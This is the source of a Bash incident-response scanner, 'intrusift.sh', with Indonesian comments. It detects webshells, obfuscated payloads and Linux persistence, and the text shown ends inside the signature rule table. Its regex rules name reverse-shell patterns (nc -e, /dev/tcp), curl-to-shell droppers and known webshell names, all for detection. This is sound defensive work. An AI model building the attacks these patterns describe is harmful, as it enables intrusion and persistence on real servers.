#!/usr/bin/env bash
# ============================================================================
#  intrusift.sh — Linux Threat Detection & Digital Forensics Scanner
# ----------------------------------------------------------------------------
#  "Find the Intrusion. Preserve the Evidence."
#
#  ALAT DEFENSIF (blue team / incident response):
#    - Deteksi berlapis: syntax (variasi pemanggilan fungsi berisiko), input
#      HTTP, obfuscasi (base64/gzip/rot13/hex), eksekusi, perilaku file
#      (upload/write/skrip tersembunyi), persistence Linux, dan korrelasi
#      kontekstual multi-indikator per file.
#    - Bahasa/platform: PHP, JSP, ASP/ASPX, Python, Perl/CGI, Shell, JS/Node,
#      konfigurasi web (.htaccess/.user.ini), persistence Linux.
#    - Lapisan multiline: pola lintas-baris di-flat-kan utk deteksi evasi
#      whitespace/newline.
#    - Pemeriksaan persistence DFIR: crontab, authorized_keys, systemd,
#      rc.local/init.d, ld.so.preload, sudoers, /tmp & /dev/shm, uid-0.
#    - Output: TXT, JSON, CSV, HTML (semua dibuat sekaligus).
#    - "--list-rules" menampilkan SEMUA aturan (signature + persistence +
#      heuristik + korelasi) dgn ID/kategori/severity/kondisi/penjelasan.
#    - "--selftest" membuat fixture uji (non-fungsional) lalu memverifikasi
#      mesin deteksi & penulisan laporan.
#
#  Alat ini HANYA MEMBACA dan melaporkan; tidak mengubah/menghapus apa pun.
#  Butuh bash >= 4. Jalankan sebagai root agar pemeriksaan persistence lengkap.
#
#  Contoh:
#    ./intrusift.sh -d /var/www
#    ./intrusift.sh -d /var/www -d /home/user/public_html -o /tmp/rep
#    ./intrusift.sh --list-rules
#    ./intrusift.sh --selftest
# ============================================================================
set -o pipefail

VERSION="1.0.1"

# Changelog v1.0.1 (audit Cloud Shell):
#   - persistence: komentar dibedakan dari instruksi aktif (cron/sudoers/rc/init.d);
#     URL dalam komentar tidak lagi menghasilkan HIGH (FP man-db).
#   - sudoers: NOPASSWD dilaporkan sebagai "perlu ditinjau" dgn konteks (default
#     distro LOW / lainnya MEDIUM), + pemeriksaan permission (mode 0440, owner
#     root) dan validasi syntax via visudo bila tersedia (sistem live saja).
#   - ssh: dibedakan konfigurasi tertulis vs efektif (sshd first-match + Include),
#     dan keberadaan config vs daemon berjalan/listening + batasan didokumentasi.
#   - --list-rules: menampilkan SEMUA aturan (signature + persistence + heuristik
#     + korelasi) dgn ID/kategori/severity/kondisi/penjelasan; konsistensi daftar
#     diverifikasi --selftest terhadap kode.

if [[ -z "${BASH_VERSION:-}" ]] || (( BASH_VERSINFO[0] < 4 )); then
  echo "ERROR: butuh bash >= 4. Jalankan ulang dengan: bash $0" >&2
  exit 2
fi

# ----------------------------------------------------------------------------
# Konfigurasi default
# ----------------------------------------------------------------------------
WEBROOTS=()          # direktori webroot yang discan (bisa banyak via -d)
OUTDIR=""            # direktori output laporan
SYSROOT="/"          # akar sistem utk pemeriksaan persistence (dukung image mount)
DO_WEB=1; DO_PERSIST=1; DO_HEUR=1; DO_PROC=1
FAST=0
RECENT_DAYS=7
MAX_FILE_MB=64
QUIET=0
NO_COLOR=0
LIST_RULES=0
SELFTEST=0

SEV_ORDER=(CRITICAL HIGH MEDIUM LOW INFO)
N_CRIT=0; N_HIGH=0; N_MED=0; N_LOW=0; N_INFO=0
TOTAL_FINDINGS=0
CAPPED=0
MAX_FINDINGS=8000
DOTCOUNT=0
RECENTCOUNT=0

# Temuan (array paralel)
F_SEV=(); F_CAT=(); F_FILE=(); F_LINE=(); F_RULE=(); F_SNIP=(); F_NOTE=()
declare -A SEENKEY=()   # dedupe rule|file|line
declare -A HITCAP=()    # cap 3 temuan per rule per file
declare -A SEV_COUNT=()

RULE_SEV=(); RULE_CAT=(); RULE_ID=(); RULE_RE=(); RULE_NOTE=()
# Registry check NON-signature (persistence/heuristik/korelasi/sistem) —
# diisi load_nonsig_rules; dipakai --list-rules & verifikasi konsistensi selftest.
NS_CAT=(); NS_SEV=(); NS_ID=(); NS_COND=(); NS_NOTE=()

OUT_TXT=""; OUT_JSON=""; OUT_CSV=""; OUT_HTML=""
WORKDIR=""; ERRLOG=""; FILES_LIST=""; SUSALL=""; ALLLIST=""

# ----------------------------------------------------------------------------
# Warna & pesan
# ----------------------------------------------------------------------------
if [[ -t 1 && ${NO_COLOR} -eq 0 ]]; then
  C_RED=$'\033[1;31m'; C_YEL=$'\033[1;33m'; C_CYN=$'\033[1;36m'
  C_GRN=$'\033[1;32m'; C_DIM=$'\033[2m'; C_B=$'\033[1m'; C_0=$'\033[0m'
else
  C_RED=""; C_YEL=""; C_CYN=""; C_GRN=""; C_DIM=""; C_B=""; C_0=""
fi

log()  { (( QUIET )) && return 0; printf '%s\n' "$*"; }
hdr()  { log ""; log "${C_B}${C_CYN}== $* ==${C_0}"; }
warn() { log "${C_YEL}[!]${C_0} $*" >&2; }
errm() { printf '%s[✗]%s %s\n' "$C_RED" "$C_0" "$*" >&2; }
okm()  { log "${C_GRN}[✓]${C_0} $*"; }

sev_color() {
  case "$1" in
    CRITICAL) printf '%s' "$C_RED" ;;
    HIGH)     printf '%s' "$C_RED" ;;
    MEDIUM)   printf '%s' "$C_YEL" ;;
    LOW)      printf '%s' "$C_DIM" ;;
    *)        printf '' ;;
  esac
}

# ----------------------------------------------------------------------------
# Helper temuan
# ----------------------------------------------------------------------------
add_finding() {
  # add_finding SEV CATEGORY FILE LINE RULE SNIPPET NOTE
  local sev=$1 cat=$2 file=$3 line=$4 rule=$5 snip=$6 note=$7
  (( TOTAL_FINDINGS >= MAX_FINDINGS )) && { CAPPED=1; return 0; }
  local key="${rule}|${file}|${line}"
  [[ -n "${SEENKEY[$key]:-}" ]] && return 0
  SEENKEY[$key]=1
  local hkey="${rule}|${file}"
  local hc="${HITCAP[$hkey]:-0}"
  (( hc >= 3 )) && return 0
  HITCAP[$hkey]=$((hc + 1))
  # bersihkan snippet: buang char kontrol, tab -> spasi, potong 180 char
  snip=$(printf '%s' "$snip" | LC_ALL=C tr -d '\000-\010\013\014\016-\037' 2>/dev/null)
  snip=${snip//$'\t'/ }
  snip=${snip//$'\r'/}
  (( ${#snip} > 180 )) && snip="${snip:0:180}…"
  snip=${snip#"${snip%%[! ]*}"}      # trim kiri
  snip=${snip%"${snip##*[! ]}"}      # trim kanan
  F_SEV+=("$sev"); F_CAT+=("$cat"); F_FILE+=("$file"); F_LINE+=("$line")
  F_RULE+=("$rule"); F_SNIP+=("$snip"); F_NOTE+=("$note")
  TOTAL_FINDINGS=$((TOTAL_FINDINGS + 1))
  case "$sev" in
    CRITICAL) N_CRIT=$((N_CRIT+1)); SEV_COUNT[CRITICAL]=$N_CRIT ;;
    HIGH)     N_HIGH=$((N_HIGH+1)); SEV_COUNT[HIGH]=$N_HIGH ;;
    MEDIUM)   N_MED=$((N_MED+1));   SEV_COUNT[MEDIUM]=$N_MED ;;
    LOW)      N_LOW=$((N_LOW+1));   SEV_COUNT[LOW]=$N_LOW ;;
    *)        N_INFO=$((N_INFO+1)); SEV_COUNT[INFO]=$N_INFO ;;
  esac
  return 0
}

sev_count() { case "$1" in CRITICAL) echo $N_CRIT;; HIGH) echo $N_HIGH;; MEDIUM) echo $N_MED;; LOW) echo $N_LOW;; *) echo $N_INFO;; esac; }

# ----------------------------------------------------------------------------
# Escape utk penulis output
# ----------------------------------------------------------------------------
json_esc() {
  local s=$1
  s=${s//\\/\\\\}
  s=${s//\"/\\\"}
  s=${s//$'\t'/ }
  s=${s//$'\r'/}
  s=${s//$'\n'/ }
  printf '%s' "$s"
}
csv_esc() {
  local s=$1
  s=$(printf '%s' "$s" | LC_ALL=C tr -d '\000-\010\013\014\016-\037' 2>/dev/null)
  s=${s//\"/\"\"}
  printf '"%s"' "$s"
}
html_esc() {
  printf '%s' "$1" | sed -e 's/&/\&amp;/g' -e 's/</\&lt;/g' -e 's/>/\&gt;/g' -e 's/"/\&quot;/g'
}

# ----------------------------------------------------------------------------
# Bantuan & daftar aturan
# ----------------------------------------------------------------------------
usage() {
cat <<EOF
intrusift.sh v${VERSION} — Linux Threat Detection & Digital Forensics Scanner
"Find the Intrusion. Preserve the Evidence."

PAKAI:
  ./intrusift.sh -d /var/www [opsi]
  ./intrusift.sh -d /var/www -d /srv/www  (banyak webroot)
  ./intrusift.sh --list-rules     (tampilkan SEMUA aturan)
  ./intrusift.sh --selftest       (uji mesin deteksi dgn fixture inert)
  ./intrusift.sh --version        (tampilkan versi)

OPS:
  -d, --dir DIR         webroot/direktori yang discan (bisa diulang).
                        Tanpa -d, lokasi umum dicoba otomatis
                        (/var/www, /var/www/html, /usr/share/nginx/html, /srv).
  -o, --outdir DIR      direktori output (default: ./intrusift-report-<timestamp>)
      --sysroot DIR     akar sistem utk cek persistence (default /).
                        Peka cek image/disk yang di-mount: --sysroot /mnt/disk
      --fast            hanya signature grep (tanpa heuristik, persistence, proses)
      --no-heuristics   tanpa heuristik nama file/obfuscasi
      --no-persistence  tanpa pemeriksaan persistence DFIR
      --no-process      tanpa cek proses live
      --recent-days N   file web dimodifikasi N hari terakhir dilaporkan (default 7)
      --max-size MB     lewati file > MB (default 64)
      --list-rules      tampilkan SEMUA aturan (signature + persistence + heuristik)
                        dgn ID, kategori, severity, kondisi deteksi, penjelasan
      --selftest        uji diri: fixture inert + verifikasi deteksi, laporan,
                        dan konsistensi inventaris aturan
  -q                    senyap (hanya laporan)
      --no-color        tanpa warna
      --version         tampilkan versi
  -h, --help            bantuan ini

OUTPUT (semua dibuat di OUTDIR):
  report.txt   laporan manusia      report.json  terstruktur (machine-readable)
  report.csv   untuk spreadsheet    report.html  ringkasan interaktif

EXIT CODE: 0 = bersih/tanpa CRITICAL-HIGH; 1 = ada temuan CRITICAL/HIGH; 2 = salah pakai.
EOF
}

load_nonsig_rules() {
  (( ${#NS_ID[@]} > 0 )) && return 0
  local cat sev id cond note
  # --- NSRULES-BEGIN (blok data; dikecualikan saat selftest memverifikasi kode)
  while IFS='~' read -r cat sev id cond note; do
    [[ -z "$id" ]] && continue
    NS_CAT+=("$cat"); NS_SEV+=("$sev"); NS_ID+=("$id"); NS_COND+=("$cond"); NS_NOTE+=("$note")
  done <<'NSRULES'
heuristik~HIGH~DOUBLE_EXT~nama file double-extension terbalik (*.php.jpg)~Skrip PHP menyamar sebagai media/dokumen — cek konten.
heuristik~HIGH~IMG_SCRIPT~nama media diikuti ekstensi skrip (*.jpg.php/.jsp/.asp)~Pola upload bypass.
heuristik~HIGH~HIDDEN_SCRIPT~dotfile skrip (.x.php/.x.sh)~Backdoor sering disembunyikan sebagai dotfile.
heuristik~MEDIUM~HASH_NAME~nama heksadesimal >=16 char + .php~Nama khas file drop malware.
heuristik~MEDIUM~LONG_NAME~nama acak panjang >=28 char + .php~Perlu triase manual.
heuristik~HIGH~UPLOAD_DIR_SCRIPT~skrip di uploads/media/images/tmp/...~Tidak seharusnya ada skrip di direktori upload.
heuristik~MEDIUM~BACKUP_SCRIPT~skrip dgn ekstensi backup (.bak/.old/.orig/...)~Backup skrip terekspos = bocor source code.
heuristik~INFO~DOTFILE~dotfile lain di webroot (kecuali whitelist)~Listing utk triase cepat.
htaccess~HIGH~HTACCESS_TAMPER~.htaccess/.user.ini memuat auto_prepend/append_file, AddType/AddHandler php, php_flag engine off~Persistence PHP klasik via konfigurasi webserver.
heuristik~MEDIUM~ENV_FILE~file .env di webroot~Kredensial terekspos; pastikan ditolak webserver.
heuristik~MEDIUM~GIT_EXPOSED~direktori .git di webroot~Seluruh source bisa diunduh.
heuristik~HIGH~PHP_IN_IMAGE~file gambar/PDF berisi <?php~Poliglot upload (gambar yang bisa dieksekusi).
heuristik~HIGH~POLYGLOT_HEADER~file .php diawali magic byte GIF89a/GIF87a~Skrip PHP menyamar sebagai gambar.
heuristik~INFO~RECENT_FILES~skrip web diubah <= N hari terakhir (default 7)~Triase: apakah sesuai jadwal deployment.
php~CRITICAL~MULTILINE_EXEC_INPUT~eval/assert/system/exec dst + input HTTP dipisah baris (file di-flat-kan)~Evasi inspeksi satu baris — RCE.
php~CRITICAL~MULTILINE_DECODE_EXEC~rantai decode -> eksekusi dipisah baris~Payload tersembunyi lintas baris.
php~CRITICAL~BACKTICK_INPUT~backtick shell_exec dgn input HTTP di file PHP~RCE (setara shell_exec).
php~MEDIUM~BACKTICK_VAR~backtick dgn variabel di file PHP~Triase: shell exec via backtick.
korrelasi~HIGH~CORR_FULL~exec + input + decode dalam satu file~Kombinasi layak triase serius (bisa pustaka sah).
korrelasi~HIGH~CORR_EXEC_DECODE~exec + decode dalam satu file~Payload terenkode berpotensi dijalankan.
korrelasi~HIGH~CORR_EXEC_INPUT~exec + token input HTTP dalam satu file~Korelasi lintas baris perlu ditinjau.
korrelasi~MEDIUM~CORR_WRITE_DECODE~penulisan file + decode dalam satu file~Dropper mungkin; umum di admin CMS.
korrelasi~MEDIUM~CORR_WRITE_INPUT~penulisan file + token input dalam satu file~Umum di form admin CMS.
persistence~HIGH~CRON_SUSPICIOUS~indikator kuat (curl/wget/ncat//dev/tcp/base64/python -c/perl -e/php -r//tmp//dev/shm/pipe-ke-sh) pada BARIS AKTIF cron (crontab, cron.d, spool, cron.hourly/daily/weekly/monthly)~Komentar TIDAK dinilai (FP man-db diperbaiki v1.0.1); verifikasi apakah pekerjaan admin sah.
persistence~MEDIUM~CRON_URL~URL telanjang pada baris AKTIF cron tanpa downloader umum~Perlu tinjauan; URL di dalam komentar tidak dilaporkan.
persistence~MEDIUM~CRON_REBOOT~entri @reboot aktif di cron~Verifikasi pemilik dan perintahnya.
persistence~MEDIUM~SSH_FORCED_CMD~authorized_keys memuat command=/no-pty/permitopen/environment=~Bisa sah (git/rsync); verifikasi pemilik.
persistence~INFO~SSH_KEY_FILE~keberadaan file authorized_keys (+mtime)~mtime aneh = dicurigai.
persistence~LOW~SSHD_ROOT_LOGIN~PermitRootLogin AKTIF (bukan komentar) di sshd_config/sshd_config.d~prohibit-password/without-password=LOW; yes=MEDIUM; kemunculan setelah pertama ditandai tidak-efektif (sshd first-match).
persistence~INFO~SSHD_ROOT_EFFECTIVE~ringkasan nilai EFEKTIF PermitRootLogin (kemunculan pertama + Include inline)~Tanpa entri aktif = default OpenSSH prohibit-password; parser first-match sederhana (Match tidak dievaluasi penuh).
persistence~INFO~SSHD_DAEMON~status sshd berjalan (pgrep) & listening (ss/netstat port 22+Port directive)~Keberadaan config ≠ daemon berjalan; hanya sistem live — sysroot non-live = batasan terdokumentasi.
persistence~MEDIUM~SSHD_EMPTY_PASSWORDS~PermitEmptyPasswords yes aktif~Nyaris selalu salah konfigurasi.
persistence~HIGH~SYSTEMD_SUSPICIOUS~baris Exec*/Environment/OnCalendar unit systemd memuat indikator kuat~Komentar unit otomatis terkecuali (hanya baris tsb yang dicek).
persistence~INFO~SYSTEMD_UNIT~listing unit di /etc/systemd/system (+mtime)~Triase: unit dikenal?
persistence~HIGH~RC_SUSPICIOUS~baris AKTIF rc.local memuat indikator kuat~Komentar diabaikan.
persistence~HIGH~INITD_SUSPICIOUS~baris AKTIF skrip init.d memuat indikator kuat (downloader/interpreter//dev/tcp — tanpa /tmp: umum sah di init.d)~Komentar header/dokumentasi diabaikan.
persistence~CRITICAL~LD_PRELOAD~/etc/ld.so.preload berisi entri~Indikasi kuat rootkit (library hijack).
persistence~CRITICAL~PASSWD_UID0~UID 0 pada akun selain root di /etc/passwd~Jalur akses root tersembunyi.
persistence~LOW~SUDOERS_NOPASSWD~NOPASSWD pada baris AKTIF sudoers (/etc/sudoers, sudoers.d)~Konteks: default distro (%sudo/%admin/%wheel/root)=LOW, lainnya=MEDIUM, untuk ALL=HIGH. Komentar dan #uid dibedakan. Konfigurasi perlu ditinjau, bukan otomatis malware.
persistence~LOW~SUDOERS_PERMS~permission sudoers: mode != 0440 -> LOW; writable non-root / owner bukan root -> HIGH~visudo: 'bad permissions, should be mode 0440'.
persistence~MEDIUM~SUDOERS_SYNTAX~syntax/parse error via visudo -c (hanya sistem live dgn visudo); bila dilewati -> INFO batasan~Konfigurasi bisa gagal dimuat/terindikasi diubah.
persistence~HIGH~TMP_EXEC~file executable/skrip di /tmp,/var/tmp,/dev/shm~Lokasi favorit malware.
persistence~CRITICAL~PROC_REVSHELL~pola reverse shell/tunnel (nc -e,/dev/tcp,bash -i>&,socket) pada proses live~Verifikasi PID dan parent.
sistem~INFO~PERM_DENIED~jumlah lokasi yang ditolak akses saat scan~Jalankan ulang sebagai root utk hasil lengkap.
NSRULES
  # --- NSRULES-END
  return 0
}

list_rules() {
  load_rules
  load_nonsig_rules
  printf 'INTRUSIFT v%s — INVENTARIS SEMUA ATURAN\n' "$VERSION"
  printf '%s\n' "(signature grep + persistence + heuristik + korelasi + sistem). Konsistensi"
  printf '%s\n' " daftar diverifikasi --selftest: setiap ID yang di-emit kode wajib ada di sini."
  printf '%s\n'
  printf '%s\n' "== A. SIGNATURE RULES (grep -E atas file web; kategori = bahasa/target) =="
  printf '%s\n' "------------------------------------------------------------------------"
  printf '%-22s %-9s %-9s %s\n' "ID" "KATEGORI" "SEVERITY" "KONDISI DETEKSI (ERE)"
  printf '%s\n' "------------------------------------------------------------------------"
  local i
  for i in "${!RULE_ID[@]}"; do
    printf '%-22s %-9s %-9s %s\n' "${RULE_ID[$i]}" "${RULE_CAT[$i]}" "${RULE_SEV[$i]}" "${RULE_RE[$i]}"
    printf '    %s\n' "${RULE_NOTE[$i]}"
  done
  printf '%s\n' "------------------------------------------------------------------------"
  printf '%s\n' "== B. CHECKS NON-SIGNATURE (persistence/heuristik/korelasi/sistem) =="
  printf '%s\n' "------------------------------------------------------------------------"
  printf '%-22s %-12s %-11s %s\n' "ID" "KATEGORI" "SEVERITY" "KONDISI DETEKSI"
  printf '%s\n' "------------------------------------------------------------------------"
  for i in "${!NS_ID[@]}"; do
    printf '%-22s %-12s %-11s %s\n' "${NS_ID[$i]}" "${NS_CAT[$i]}" "${NS_SEV[$i]}" "${NS_COND[$i]}"
    printf '    %s\n' "${NS_NOTE[$i]}"
  done
  printf '%s\n' "------------------------------------------------------------------------"
  printf 'Total aturan: %d signature + %d non-signature = %d\n' \
    "${#RULE_ID[@]}" "${#NS_ID[@]}" "$(( ${#RULE_ID[@]} + ${#NS_ID[@]} ))"
}

# ----------------------------------------------------------------------------
# Parse argumen CLI
# ----------------------------------------------------------------------------
parse_args() {
  while [[ $# -gt 0 ]]; do
    case "$1" in
      -d|--dir)      WEBROOTS+=("${2:?}"); shift 2 ;;
      -o|--outdir)   OUTDIR="$2"; shift 2 ;;
      --sysroot)     SYSROOT="${2%/}"; [[ -z "$SYSROOT" ]] && SYSROOT="/"; shift 2 ;;
      --fast)        FAST=1; DO_HEUR=0; DO_PERSIST=0; DO_PROC=0; shift ;;
      --no-heuristics)  DO_HEUR=0; shift ;;
      --no-persistence) DO_PERSIST=0; shift ;;
      --no-process)     DO_PROC=0; shift ;;
      --recent-days) RECENT_DAYS="${2:?}"; shift 2 ;;
      --max-size)    MAX_FILE_MB="${2:?}"; shift 2 ;;
      --list-rules)  LIST_RULES=1; shift ;;
      --selftest)    SELFTEST=1; shift ;;
      -q|--quiet)    QUIET=1; shift ;;
      --no-color)    NO_COLOR=1; shift ;;
      -h|--help)     usage; exit 0 ;;
      --version)     echo "intrusift.sh v${VERSION}"; exit 0 ;;
      *)             errm "argumen tidak dikenal: $1"; usage; exit 2 ;;
    esac
  done
  if (( LIST_RULES )); then list_rules; exit 0; fi
  if [[ ${#WEBROOTS[@]} -eq 0 && ${SELFTEST} -eq 0 ]]; then
    local d
    for d in /var/www /var/www/html /usr/share/nginx/html /srv /opt/lampp/htdocs /home/*/public_html; do
      [[ -d "$d" ]] && WEBROOTS+=("$d")
    done
    if [[ ${#WEBROOTS[@]} -eq 0 ]]; then
      errm "Tidak ada webroot ditemukan otomatis. Gunakan: -d /path/ke/webroot"
      exit 2
    fi
    warn "Tanpa -d; memakai webroot terdeteksi: ${WEBROOTS[*]}"
  fi
  if [[ -z "$OUTDIR" ]]; then
    OUTDIR="$PWD/intrusift-report-$(date +%Y%m%d-%H%M%S)"
  fi
  # absolutisasi: scan_root melakukan pushd ke webroot; work files harus tetap valid
  case "$OUTDIR" in
    /*) ;;
    *)  OUTDIR="$PWD/$OUTDIR" ;;
  esac
  mkdir -p "$OUTDIR" || { errm "Tidak bisa membuat OUTDIR: $OUTDIR"; exit 2; }
  OUTDIR=$(cd "$OUTDIR" && pwd)
}

# ----------------------------------------------------------------------------
# Aturan signature (format: SEV~BAHASA~ID~REGEX_ERE~CATATAN)
# ----------------------------------------------------------------------------
load_rules() {
  (( ${#RULE_ID[@]} > 0 )) && return 0
  local sev cat id re note
  while IFS='~' read -r sev cat id re note; do
    [[ "$sev" =~ ^(CRITICAL|HIGH|MEDIUM|LOW|INFO)$ ]] || continue
    [[ -z "$id" ]] && continue
    RULE_SEV+=("$sev"); RULE_CAT+=("$cat"); RULE_ID+=("$id")
    RULE_RE+=("$re");   RULE_NOTE+=("$note")
  done <<'RULES'
CRITICAL~php~EVAL_INPUT~\beval\s*(/\*[^*]*\*/)?\s*\(\s*\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES)~eval() dengan input HTTP (toleran komentar) — RCE nyaris pasti
CRITICAL~php~ASSERT_INPUT~[^.a-zA-Z0-9_:>]assert\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)@^assert\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~assert() sebagai eval alternatif dengan input HTTP
CRITICAL~php~SUPERGLOBAL_CALL~\$_(GET|POST|REQUEST|COOKIE)\[[^]]{1,60}\]\s*\(~superglobal dipanggil sebagai fungsi: $_GET['f']($arg) pola khas webshell
CRITICAL~php~VARFUNC_INPUT~\$\w+\s*\(\s*\$_(GET|POST|REQUEST|COOKIE|SERVER)\s*\[~fungsi via variabel ($f) menerima input berindeks: $f($_POST['c'])
CRITICAL~php~CMD_INPUT~(system|shell_exec|passthru|exec|popen|proc_open)\s*\([^;]{0,80}\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES)~eksekusi perintah yang menyertai input HTTP — RCE
CRITICAL~php~INCLUDE_INPUT~\b(include|require)(_once)?\s*\(?\s*\$_(GET|POST|REQUEST|COOKIE)~include/require dari input HTTP (RFI/LFI backdoor)
CRITICAL~php~WRITE_INPUT~file_put_contents\s*\([^;]{0,80}\$_(GET|POST|REQUEST|FILES|COOKIE)~menulis file dari input HTTP — uploader shell
CRITICAL~php~UPLOAD_INPUT~move_uploaded_file\s*\([^;]{0,80}\$_(POST|REQUEST|GET|COOKIE)~tujuan upload dikendalikan input selain FILES — dropper
CRITICAL~php~PREG_E~preg_replace\s*\(\s*['"][^'"]{0,120}/e['"]~preg_replace dengan modifier /e = eval tersembunyi (PHP <7)
CRITICAL~php~CALLUSER_RCE~call_user_func(_array)?\s*\(\s*['"]?(assert|eval|system|shell_exec|passthru|exec|base64_decode)~call_user_func ke fungsi eksekusi/decode
CRITICAL~php~DECODE_INPUT~(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~payload di-decode langsung dari input HTTP
CRITICAL~php~EVAL_DECODE_CHAIN~\beval\s*\(\s*(base64_decode|gzinflate|gzuncompress|str_rot13)\s*\(~eval(gzinflate(base64_decode(...))) rantai decode klasik
CRITICAL~php~DECODE_CHAIN~((base64_decode|gzinflate|gzuncompress|str_rot13)\s*\(\s*){2,}~dua fungsi decode berantai tanpa input — payload tersembunyi
CRITICAL~names~WEBSHELL_NAMES~(FilesMan|c99shell|r57shell|\bwso\b|b374k|IndoXploit|w4ck1ng|AnonGhost|EgY_SpIdEr|jspSpy|AspxSpy|AspSpy|hacktool)~nama webshell terkenal muncul di file
CRITICAL~jsp~JSP_RUNTIME~Runtime\s*\.\s*getRuntime\s*\(\s*\)\s*\.\s*exec~eksekusi perintah OS dari JSP (toleran spasi)
CRITICAL~jsp~JSP_EXEC_PARAM~Runtime\s*\.\s*getRuntime\s*\(\s*\)\s*\.\s*exec\s*\([^;]{0,60}getParameter|getParameter\s*\([^;]{0,60}\)[^;]{0,40}Runtime\s*\.\s*getRuntime|new\s+ProcessBuilder\s*\([^;]{0,60}getParameter|getParameter\s*\([^;]{0,60}\)[^;]{0,40}new\s+ProcessBuilder~parameter request diteruskan ke Runtime.exec/ProcessBuilder
CRITICAL~jsp~JSP_EVAL_PARAM~eval\s*\([^;]{0,80}getParameter|getParameter\s*\([^;]{0,60}\)\s*;?[^;]{0,40}eval\s*\(~ScriptEngine.eval dengan parameter request
CRITICAL~asp~ASP_EVAL~(eval|ExecuteGlobal|Execute)\s*\(\s*Request[\.\[(]~eval/Execute/ExecuteGlobal(Request[...]) pola China Chopper ASP
CRITICAL~asp~ASPX_PROC_REQ~Process\.Start\s*\([^;]{0,80}Request\s*\[~Process.Start dengan request ASP.NET — RCE
CRITICAL~js~JS_EXEC_INPUT~(eval|new\s+Function)\s*\(\s*(atob|Buffer\.from|req\.(body|query|params|headers))|(exec|execSync|spawn)\s*\(\s*(atob|req\.(body|query|params|headers))~eval/Function/exec Node.js dengan argumen input eksternal/atob — RCE
CRITICAL~pypl~PY_EXEC_INPUT~os\.system\s*\([^)]*(argv|environ|input|form|request)|subprocess\.[a-z_]+\s*\([^)]*(argv|environ|input|form|request|shell\s*=\s*True)~os.system/subprocess dengan input luar — RCE CGI
CRITICAL~pypl~PY_EVAL_INPUT~[^.a-zA-Z0-9_:>](eval|exec)\s*\(\s*(request|input|base64|os\.environ|sys\.argv)@^(eval|exec)\s*\(\s*(request|input|base64|os\.environ|sys\.argv)~eval/exec atas data eksternal (CGI)
CRITICAL~pypl~PL_SYS_INPUT~system\s*\([^)]*(param|ENV|ARGV)~system() Perl dengan input CGI/argv
HIGH~php~SYSTEM_STANDALONE~[^.a-zA-Z0-9_:>]system\s*\(@^system\s*\(~system() di file web (triase: bisa code framework)
HIGH~php~EXEC_STANDALONE~[^.a-zA-Z0-9_:>]exec\s*\(@^exec\s*\(~exec() di file web (abaikan .exec( milik JS/RegExp)
HIGH~php~SHELLFUNCS~(shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(~fungsi eksekusi proses di file web
HIGH~php~DROPPER~(file_put_contents|fwrite|fputs)[^;]{0,120}(base64_decode|gzinflate|str_rot13)|(base64_decode|gzinflate|str_rot13)[^;]{0,120}(file_put_contents|fwrite|fputs)~menulis hasil decode ke disk — dropper
HIGH~php~B64_PAYLOAD~(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin)\s*\(\s*['"][A-Za-z0-9+/]{80,}={0,2}['"]~decode string base64 panjang yang di-hardcode
HIGH~php~CHAIN_CHR~(chr\(\d+\)\s*\.\s*){5,}~rantai chr() — obfuscasi karakter demi karakter
HIGH~generic~HEX_OBFUS~(\\x[0-9a-fA-F]{2}){32,}~runtunan hex \\xHH >=32 byte — payload hex-encoded
HIGH~generic~HEX_EVAL~(\\x65\\x76\\x61\\x6c|\\x73\\x79\\x73\\x74\\x65\\x6d)~nama fungsi eval/system di-encode hex (\\x65\\x76\\x61\\x6c)
MEDIUM~generic~B64_BLOB~['"][A-Za-z0-9+/]{300,}={0,2}['"]~blob base64 sangat panjang di file skrip (sertifikat/font sah juga memicu)
HIGH~generic~SHELL_DOWNPIPE~(curl|wget)[^|]{0,120}\|[[:space:]]*(ba|z)?sh\b@^(curl|wget)[^|]{0,120}\|[[:space:]]*(ba|z)?sh\b~curl/wget di-pipe ke shell — dropper klasik
HIGH~generic~SHELL_REVCONN~\b(nc|ncat|netcat)\b[^;]{0,60} +-e\b|/dev/tcp/~pola koneksi balik netcat /dev/tcp
HIGH~js~JS_CHILDPROC~child_process|execSync\s*\(|spawnSync\s*\(~child_process/execSync di JS/Node
HIGH~jsp~JSP_PROC~new\s+ProcessBuilder~ProcessBuilder di JSP
HIGH~jsp~JSP_SHELL~<%[^%]{0,120}(cmd\.exe|/bin/(ba|z)?sh)|(cmd\.exe|/bin/(ba|z)?sh)[^%]{0,120}%>~pemanggilan shell OS di dalam scriptlet JSP
HIGH~asp~ASP_WSH~(WSCRIPT\.SHELL|Shell\.Application|ProcessStartInfo|Process\.Start)~objek eksekusi shell Windows di ASP/ASPX
HIGH~pypl~PY_SHELLTRUE~shell\s*=\s*True~subprocess dengan shell=True
HIGH~pypl~PY_PICKLE~pickle\.loads?\s*\(~pickle.loads = RCE via deserialisasi
HIGH~pypl~PL_PIPE~open\s*\([^)]*\|~open dengan pipe di Perl — eksekusi perintah
HIGH~pypl~PY_B64_INPUT~b64decode\s*\([^)]*(argv|environ|input|request|form)~b64decode atas input eksternal
MEDIUM~php~EVAL_GENERIC~[^.a-zA-Z0-9_:>]eval\s*(/\*[^*]*\*/)?\s*\(@^eval\s*(/\*[^*]*\*/)?\s*\(~eval() semua bentuk argumen (triase: konteks menentukan)
MEDIUM~php~ASSERT_GENERIC~[^.a-zA-Z0-9_:>]assert\s*(/\*[^*]*\*/)?\s*\(@^assert\s*(/\*[^*]*\*/)?\s*\(~assert() (triase)
MEDIUM~php~CREATE_FUNC~create_function\s*\(~create_function (deprecated, vektor RCE lama)
MEDIUM~php~EXTRACT_INPUT~\bextract\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~extract input HTTP — variable overwrite
MEDIUM~php~MD5_TOKEN~\bmd5\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)~md5(input) pola token auth webshell
MEDIUM~php~PARAM_SHELLNAME~\$_(GET|POST|REQUEST|COOKIE)\[['"](cmd|shell|exec|eval|pass|pwd|z0|z1|ant|c|x|w)['"]\]~parameter bernama cmd/pass/z0/z1 dst — khas webshell
